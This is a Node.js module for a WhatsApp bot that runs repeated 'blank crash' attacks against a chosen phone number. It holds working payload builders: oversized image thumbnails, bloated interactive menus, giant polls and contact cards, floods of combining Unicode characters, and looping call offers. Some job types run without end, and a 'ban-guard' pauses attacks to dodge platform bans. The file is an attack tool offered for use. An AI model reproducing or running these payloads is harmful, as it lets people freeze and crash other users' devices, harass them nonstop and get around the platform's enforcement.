'use strict';
const banGuard = require('./ban-guard');
// bughard-blank.js — blankcrash / blankfreeze / blankperma payload runners
const chalk = require('chalk');
const fs = require('fs-extra');
const path = require('path');
const iosPack = require('./bughard-blank-ios');

const STATE_PATH = path.join(process.cwd(), 'blank-jobs.json');
const _jobs = new Map();   // jobId -> { type, target, startedAt, stopAt, count, interval }
let _seq = 0;

function _load() {
  try { const d = fs.readJsonSync(STATE_PATH); if (d && d.jobs) return d.jobs; } catch {}
  return [];
}
function _save() {
  const arr = [..._jobs.values()].map(j => ({
    id: j.id, type: j.type, target: j.target,
    startedAt: j.startedAt, stopAt: j.stopAt, count: j.count
  }));
  try { fs.writeJsonSync(STATE_PATH, { jobs: arr }, { spaces: 2 }); } catch {}
}

const _sleep = ms => new Promise(r => setTimeout(r, ms));
const _rand = (a, b) => Math.floor(Math.random() * (b - a + 1)) + a;
const _hex = n => Array.from({ length: n }, () => Math.floor(Math.random() * 16).toString(16)).join('');

// ---- payload templates ----

// 1. oversize jpeg thumb block (forces client decode stall)
function _oversizeJpeg(sock, target) {
  const thumb = Buffer.alloc(65536, 0xff);
  return sock.relayMessage(target, {
    imageMessage: {
      url: 'https://mmg.whatsapp.net/d/' + _hex(20),
      mimetype: 'image/jpeg',
      fileSha256: Buffer.alloc(32),
      fileLength: 0,
      height: 4096,
      width: 4096,
      mediaKey: Buffer.alloc(32),
      fileEncSha256: Buffer.alloc(32),
      directPath: '/v/t62.7118-24/',
      mediaKeyTimestamp: Math.floor(Date.now() / 1000),
      jpegThumbnail: thumb,
      caption: '\u200B'.repeat(2048)
    }
  }, { messageId: 'BLK_IMG_' + Date.now() + '_' + _seq });
}

// 2. fat interactive message (many rows, forces nativeFlow parser grind)
function _fatInteractive(sock, target) {
  const rows = Array.from({ length: 100 }, (_, i) => ({
    header: 'h' + i, title: 't' + i, description: 'd'.repeat(200), id: 'x' + i
  }));
  const btn = {
    name: 'quick_reply',
    buttonParamsJson: JSON.stringify({ title: 'n', sections: [{ title: 's', rows }] })
  };
  return sock.relayMessage(target, {
    interactiveMessage: {
      body: { text: 'f'.repeat(4096) },
      nativeFlowMessage: {
        messageParamsJson: JSON.stringify({
          name: 'main_menu',
          paramsJson: { screen: 'main_menu', buttons: [btn, btn, btn, btn] }
        })
      }
    }
  }, { messageId: 'BLK_INT_' + Date.now() + '_' + _seq });
}

// 3. malformed poll (Apple + Android both grind parse)
function _poisonPoll(sock, target) {
  return sock.sendMessage(target, {
    poll: {
      name: 'p'.repeat(2000),
      values: Array.from({ length: 500 }, (_, i) => 'opt_' + i + '_' + 'x'.repeat(50)),
      selectableCount: 500
    }
  });
}

// 4. mega vcard (contacts parser OOM path)
function _megaVcard(sock, target) {
  const contacts = Array.from({ length: 3000 }, (_, i) => ({
    name: 'c' + i, phoneNumber: '+1' + String(1000000000 + i)
  }));
  return sock.sendMessage(target, { contacts: { displayName: 'x', contacts } });
}

// 5. mixed burst — fires one of each in quick succession
async function _mixedBurst(sock, target) {
  // ANDROID payloads
  await _oversizeJpeg(sock, target).catch(() => {});
  await _sleep(_rand(30, 120));
  await _fatInteractive(sock, target).catch(() => {});
  await _sleep(_rand(30, 120));
  await _poisonPoll(sock, target).catch(() => {});
  await _sleep(_rand(30, 120));
  await _megaVcard(sock, target).catch(() => {});
  await _sleep(_rand(30, 120));
  // iOS payloads
  await iosPack.iosStickerBomb(sock, target).catch(() => {});
  await _sleep(_rand(30, 120));
  await iosPack.iosLocationFlood(sock, target).catch(() => {});
  await _sleep(_rand(30, 120));
  await iosPack.iosRtlBomb(sock, target).catch(() => {});
  await _sleep(_rand(30, 120));
  await iosPack.iosDocNest(sock, target).catch(() => {});
  await _sleep(_rand(30, 120));
  await iosPack.iosWaveFlood(sock, target).catch(() => {});
}

async function _permBlankClick(sock, target) {
  try {
    await sock.sendMessage(target, {
      text: String.fromCharCode(0x0A4D).repeat(5000),
      contextInfo: {
        forwardingScore: 999,
        isForwarded: true,
        forwardedNewsletterMessageInfo: {
          newsletterJid: "120363000000000000@newsletter",
          newsletterName: "DEMMY",
          serverMessageId: 1
        }
      }
    });
  } catch (e) {
    console.log(chalk.red("[BLANK-CLICK] send err:"), e.message);
  }
}

async function _textSpam(sock, target) {
  await sock.sendMessage(target, { text: "꧀".repeat(3000) });
}
async function _rotatePayload(sock, target, idx) {
  const shape = (idx || 0) % 4;
  if (shape === 0) return await _mixedBurst(sock, target);
  if (shape === 1) return await _textSpam(sock, target);
  if (shape === 2) return await sock.sendMessage(target, { text: "꧀".repeat(5000), contextInfo: { forwardingScore: 999, isForwarded: true, forwardedNewsletterMessageInfo: { newsletterJid: "120363000000000000@newsletter", newsletterName: "DEMMY", serverMessageId: 1 } } });
  return await sock.sendMessage(target, { text: "꧀".repeat(4000) + "\n" + "꧀".repeat(1000) });
}

async function _pollBomb(sock, target) {
  const opts = [];
  for (let i = 0; i < 12; i++) opts.push({ optionName: "꧀".repeat(120) + i });
  await sock.sendMessage(target, {
    poll: { name: "꧀".repeat(200), values: opts.map(o => o.optionName), selectableCount: 1 }
  });
}
async function _ringOnce(sock, target) {
  try {
    const call = await sock.offerCall(target, { audio: Buffer.alloc(1024) });
    if (call && call.id) {
      setTimeout(() => { try { call.terminate(); } catch {} }, 4000);
    }
    return true;
  } catch (e) {
    console.log(chalk.yellow("[CALLBOMB] ring err:"), e.message);
    return false;
  }
}
async function _callBombCycle(sock, target, idx) {
  const phase = (idx || 0) % 3;
  if (phase === 0) { await _ringOnce(sock, target); await _sleep(20000); return; }
  if (phase === 1) { await _pollBomb(sock, target); await _sleep(600); await _pollBomb(sock, target); await _sleep(600); await _pollBomb(sock, target); return; }
  await _sleep(15000);
}

async function _comboKillCycle(sock, target, idx) {
  const phase = (idx || 0) % 6;
  try {
    if (phase === 0 || phase === 2 || phase === 4) { await _mixedBurst(sock, target); return; }
    if (phase === 1) { await _ringOnce(sock, target); await _sleep(12000); return; }
    if (phase === 3) { await _pollBomb(sock, target); await _sleep(400); await _pollBomb(sock, target); await _sleep(400); await _pollBomb(sock, target); return; }
    await _sleep(2500);
  } catch (e) { throw e; }
}

// ---- job runners ----

async function _runJob(sock, job) {
  const isPerma = job.type === 'blankperma' || job.type === 'blankclick' || job.type === 'locktarget' || job.type === 'callbomb' || job.type === 'combokill';
  const interval = job.type === 'blankclick' ? _rand(4000, 8000) : (job.type === 'locktarget' ? _rand(800, 1500) : (job.type === 'callbomb' ? 1500 : (job.type === 'combokill' ? 900 : (isPerma ? 30000 : _rand(800, 1800)))));
  while (_jobs.has(job.id)) {
    if (!isPerma && Date.now() >= job.stopAt) {
      console.log(chalk.yellow('[BLANK] job ' + job.id + ' duration complete'));
      _jobs.delete(job.id);
      _save();
      break;
    }
    try {
      if (job.type === 'blankclick') { await _permBlankClick(sock, job.target); }
      else if (job.type === 'locktarget') { await _rotatePayload(sock, job.target, job.count || 0); }
      else if (job.type === 'callbomb') { await _callBombCycle(sock, job.target, job.count || 0); }
      else if (job.type === 'combokill') { await _comboKillCycle(sock, job.target, job.count || 0); }
      else { await _mixedBurst(sock, job.target); }
      job.count = (job.count || 0) + 1;
    } catch (e) {
      if (banGuard.isBanSignal(e)) {
        console.log(chalk.red('[BAN-GUARD] auto-stop ' + job.id + ' ' + job.target + ' reason=' + e.message));
        banGuard.setCooldown(job.target, e.message);
        _jobs.delete(job.id);
        _save();
        break;
      }
      console.log(chalk.red('[BLANK] burst err:'), e.message);
    }
    await _sleep(interval);
  }
}

// ---- public API ----

function start(type, sock, target, count) {
  // duration mapping: 1000 count = 2h. count in 1..1000.
  count = Math.max(1, Math.min(1000, Number(count) || 100));
  const totalMs = (count / 1000) * 2 * 60 * 60 * 1000;   // 1000 -> 2h
  if (banGuard.isCoolingDown(target)) {
    const cd = banGuard.listCooldowns().find(x => x.target === target);
    const mins = cd ? Math.ceil(cd.remainingMs/60000) : 60;
    console.log(chalk.yellow('[BAN-GUARD] refuse start — ' + target + ' cooldown ' + mins + 'min'));
    return { id: null, durationMs: 0, refused: true, reason: 'cooldown', minutesLeft: mins };
  }
  const id = type + '_' + (++_seq) + '_' + Date.now();
  const job = {
    id, type, target,
    startedAt: Date.now(),
    stopAt: (type === 'blankperma' || type === 'blankclick' || type === 'locktarget' || type === 'callbomb' || type === 'combokill') ? Infinity : Date.now() + totalMs,
    count: 0
  };
  _jobs.set(id, job);
  _save();
  console.log(chalk.cyan('[BLANK] started ' + type + ' -> ' + target + ' duration ' + Math.round(totalMs/60000) + 'min'));
  _runJob(sock, job).catch(e => console.log(chalk.red('[BLANK] job crash:'), e.message));
  return { id, durationMs: totalMs };
}

function stop(id) {
  if (!_jobs.has(id)) return false;
  _jobs.delete(id);
  _save();
  return true;
}
function stopAll(target) {
  let n = 0;
  for (const [id, j] of _jobs.entries()) {
    if (!target || j.target === target) { _jobs.delete(id); n++; }
  }
  if (n) _save();
  return n;
}
function list() { return [..._jobs.values()].map(j => ({ id: j.id, type: j.type, target: j.target, sent: j.count })); }

module.exports = { start, stop, stopAll, list };
